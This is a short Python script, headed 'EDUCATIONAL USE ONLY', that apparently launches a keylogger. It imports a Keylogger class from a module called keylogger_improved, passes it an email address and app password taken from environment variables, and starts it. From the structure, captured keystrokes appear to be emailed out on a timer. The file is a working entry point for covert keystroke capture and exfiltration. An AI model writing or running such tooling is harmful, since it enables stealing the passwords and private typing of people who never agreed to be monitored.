# ⚠️ EDUCATIONAL USE ONLY

import os
from keylogger_improved import Keylogger, DEFAULT_TIMER

EMAIL = os.getenv("KL_EMAIL", "your_email@gmail.com")
PASSWORD = os.getenv("KL_PASSWORD", "your_app_password")

my_logger = Keylogger(DEFAULT_TIMER, EMAIL, PASSWORD)
my_logger.start()
